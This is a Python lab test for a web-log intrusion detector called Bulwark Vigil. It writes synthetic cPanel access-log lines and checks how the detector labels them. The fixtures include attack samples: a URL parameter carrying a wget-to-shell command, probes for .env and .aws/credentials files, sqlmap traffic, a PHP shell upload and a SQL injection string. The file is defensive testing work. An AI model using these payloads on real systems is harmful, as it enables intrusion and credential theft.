#!/usr/bin/env python3
"""Lab test for Bulwark Vigil: fake cPanel domlogs, real-looking traffic, check the labels.
Run: python3 tests/lab.py   (uses temp folders; touches nothing on the machine)"""
import os, sys, time, json, shutil, sqlite3, subprocess, tempfile, random

HERE = os.path.dirname(os.path.abspath(__file__))
BW = os.path.join(HERE, "..", "bulwark.py")
root = tempfile.mkdtemp(prefix="bwlab-")
env = dict(os.environ, BULWARK_ETC=root + "/etc", BULWARK_LIB=root + "/lib", BULWARK_LOG=root + "/log",
           BULWARK_APP=root + "/app", BULWARK_TEST="1")
for d in ("etc", "lib", "log", "app", "domlogs/user1", "domlogs/user2"):
    os.makedirs(os.path.join(root, d), exist_ok=True)
open(root + "/etc/bulwark.conf", "w").write('LOG_SOURCE="apache"\nDOMLOG_DIR="%s/domlogs"\nREAD_EVERY="2"\n' % root)

SITES = {"shop.example.com": "user1/shop.example.com-ssl_log", "n8n.example.com": "user1/n8n.example.com-ssl_log",
         "app.example.com": "user2/app.example.com-ssl_log", "blog.example.net": "blog.example.net-ssl_log",
         "example.org": "user2/example.org"}
for f in SITES.values():
    open(os.path.join(root, "domlogs", f), "w").write('1.1.1.1 - - [01/Dec/2026:10:00:00 +0800] "GET /old HTTP/1.1" 200 1 "-" "x"\n')

BR = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36"
OFFICE = "103.2.80.196"


def line(ip, method, path, status=200, ua=BR, t=None):
    t = time.strftime("%d/%b/%Y:%H:%M:%S +0800", time.localtime(t or time.time()))
    return '%s - - [%s] "%s %s HTTP/1.1" %d 512 "-" "%s"\n' % (ip, t, method, path, status, ua)


def write(site, lines):
    with open(os.path.join(root, "domlogs", SITES[site]), "a") as f:
        f.writelines(lines)


p = subprocess.Popen([sys.executable, BW, "vigil-run"], env=env, stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
time.sleep(4)                                    # first read: offsets set at the end of the old lines

now = time.time()
L = []
# A normal browsing
for i in range(30):
    L.append(("blog.example.net", line("198.51.100.10", "GET", "/post/%d/" % i)))
    L.append(("blog.example.net", line("198.51.100.10", "GET", "/wp-content/themes/x/style.css")))
# B scanner tool
L.append(("shop.example.com", line("45.1.1.2", "GET", "/", ua="sqlmap/1.7.2#stable (https://sqlmap.org)")))
# C command in link
L.append(("shop.example.com", line("45.1.1.3", "GET", "/index.php?cmd=wget%20http://x.y/a.sh%20-O-%7Csh")))
# D secret files: many names (bad) and one name (to check)
for n in ("/.env", "/.git/config", "/wp-config.php.bak", "/backup.sql", "/.aws/credentials"):
    L.append(("example.org", line("45.1.1.4", "GET", n, 404, ua="python-requests/2.31")))
L.append(("example.org", line("45.1.1.5", "GET", "/.env", 404)))
# E n8n staff (was a false positive): never Bad
for i in range(40):
    L.append(("n8n.example.com", line("119.56.17.150", "GET", "/rest/workflows/%d" % (i % 5))))
    L.append(("n8n.example.com", line("119.56.17.150", "GET", "/types/credentials.json")))
    L.append(("n8n.example.com", line("119.56.17.150", "GET", "/types/nodes.json")))
    L.append(("n8n.example.com", line("119.56.17.150", "GET", "/healthz")))
    L.append(("n8n.example.com", line("119.56.17.150", "GET", "/assets/index-abc123.js")))
# F Joomla admin staff with MSOffice UA
for i in range(25):
    L.append(("shop.example.com", line("202.1.1.20", "GET", "/administrator/index.php?option=com_content&view=articles", ua="Microsoft Office/16.0 (Windows NT 10.0; MSOffice 16)")))
    L.append(("shop.example.com", line("202.1.1.20", "POST", "/administrator/index.php?option=com_content&task=article.save&id=%d" % i)))
# G dashboard polling, 1,288 requests in a minute, same few endpoints, no static (was a false positive)
for i in range(1288):
    L.append(("app.example.com", line("202.1.1.30", "GET", "/data/getDatas?page=%d" % (i % 4), t=now)))
# H real scraper: many different pages, fast, no images
for i in range(200):
    L.append(("blog.example.net", line("185.9.9.9", "GET", "/article-%s/" % (i * 7919 % 100000), ua="Go-http-client/1.1", t=now)))
# I password guessing
for i in range(30):
    L.append(("example.org", line("91.2.2.2", "POST", "/wp-login.php", 200)))
# J shell upload
L.append(("shop.example.com", line("45.1.1.6", "POST", "/wp-content/uploads/2026/12/x.php")))
# K office IP doing attack-looking things: never labelled
L.append(("shop.example.com", line(OFFICE, "GET", "/.env", 404, ua="sqlmap/1.7")))
# M installer upload by logged-in Joomla admin
L.append(("shop.example.com", line("202.1.1.20", "POST", "/administrator/index.php?option=com_installer&task=install.install")))

random.seed(1)
for site, l in L:
    write(site, [l])
time.sleep(6)

db = sqlite3.connect(root + "/lib/bulwark.db")
db.row_factory = sqlite3.Row
ev = [dict(r) for r in db.execute("SELECT ip, site, category, label, danger, count, pattern FROM events")]
ck = [dict(r) for r in db.execute("SELECT * FROM checks")]
cnt = db.execute("SELECT SUM(total) FROM counters").fetchone()[0]


def labels(ip):
    return sorted(set((e["label"], e["category"]) for e in ev if e["ip"] == ip))


results = []
def expect(name, ok, got):
    results.append((ok, name, got))

expect("A normal browsing -> nothing labelled", labels("198.51.100.10") == [], labels("198.51.100.10"))
expect("B sqlmap -> Bad", ("Bad", "Hacker tool") in labels("45.1.1.2"), labels("45.1.1.2"))
expect("C command in link -> Bad", ("Bad", "Command in link") in labels("45.1.1.3"), labels("45.1.1.3"))
expect("D 5 secret names -> Bad", ("Bad", "Secret files") in labels("45.1.1.4"), labels("45.1.1.4"))
expect("D 1 secret name -> To check", labels("45.1.1.5") == [("To check", "Secret files")], labels("45.1.1.5"))
expect("E n8n staff -> never Bad", not any(l[0] == "Bad" for l in labels("119.56.17.150")), labels("119.56.17.150"))
expect("E n8n staff -> nothing labelled", labels("119.56.17.150") == [], labels("119.56.17.150"))
expect("F Joomla admin + MSOffice -> nothing labelled", not any(l[1] != "File upload" for l in labels("202.1.1.20")), labels("202.1.1.20"))
expect("G polling 1,288/min -> nothing labelled", labels("202.1.1.30") == [], labels("202.1.1.30"))
expect("H scraper -> To check page grabbing", ("To check", "Page grabbing") in labels("185.9.9.9"), labels("185.9.9.9"))
expect("I password guessing -> To check", ("To check", "Password guessing") in labels("91.2.2.2"), labels("91.2.2.2"))
expect("J shell upload -> Bad", ("Bad", "Shell file") in labels("45.1.1.6"), labels("45.1.1.6"))
expect("K office IP -> nothing", labels(OFFICE) == [], labels(OFFICE))
up = [c for c in ck if c["category"] == "File upload"]
expect("M installer by logged-in admin -> To check, low danger", bool(up) and up[0]["danger"] < 40,
       [(c["danger"], c["logged_as"]) for c in up])
expect("counted every new line (not the old ones)", cnt == len(L), (cnt, len(L)))

# ---- training: mark page grabbing on blog as Good (this site, this behaviour) -> next scraper not labelled
sys.path.insert(0, os.path.join(HERE, ".."))
os.environ.update(env)
import importlib
bwm = importlib.import_module("bulwark")
st = bwm.Store(root + "/lib/bulwark.db")
gid = [c["id"] for c in ck if c["category"] == "Page grabbing"][0]
st.train(gid, "good", "site", "behaviour")
wl_ip = "77.7.7.7"
st.x("INSERT INTO whitelist(ip, note, t) VALUES(?,?,?)", (wl_ip, "test", 0))
time.sleep(22)                                   # rules reload every 20 s
L2 = [("blog.example.net", line("185.9.9.10", "GET", "/article-%d/" % (i * 31 % 100000), ua="Go-http-client/1.1")) for i in range(200)]
L2 += [("example.org", line(wl_ip, "GET", "/.env", 404))]
for site, l in L2:
    write(site, [l])
# ---- rotation: cPanel empties a log, new lines must still be read
open(os.path.join(root, "domlogs", SITES["example.org"]), "w").close()
time.sleep(3)
write("example.org", [line("45.1.1.7", "GET", "/?q=1%20union%20select%201,2", 200)])
time.sleep(6)
ev = [dict(r) for r in db.execute("SELECT ip, site, category, label, danger, count, pattern FROM events")]
expect("trained Good -> same behaviour not labelled again", labels("185.9.9.10") == [], labels("185.9.9.10"))
expect("whitelisted IP -> secret probe not labelled", labels(wl_ip) == [], labels(wl_ip))
expect("rotation -> line after emptying is read (SQL attack Bad)", ("Bad", "Database attack") in labels("45.1.1.7"), labels("45.1.1.7"))
hist = [dict(r) for r in db.execute("SELECT label, by FROM events WHERE by LIKE 'You%'")]
expect("training shows in History as Good by You", hist == [{"label": "Good", "by": "You"}], hist)

p.terminate()
out = p.communicate(timeout=10)[0].decode()
log = open(root + "/log/vigil.log").read()
hb = json.load(open(root + "/lib/vigil.heartbeat"))
print("\n".join("%s  %s%s" % ("PASS" if ok else "FAIL", n, "" if ok else "   got: %s" % (g,)) for ok, n, g in results))
print("\nheartbeat:", hb)
print("activity log:\n" + log)
if out.strip():
    print("daemon output:\n" + out[-2000:])
fails = sum(1 for r in results if not r[0])
print("\n%d passed, %d failed" % (len(results) - fails, fails))
shutil.rmtree(root, ignore_errors=True)
sys.exit(1 if fails else 0)
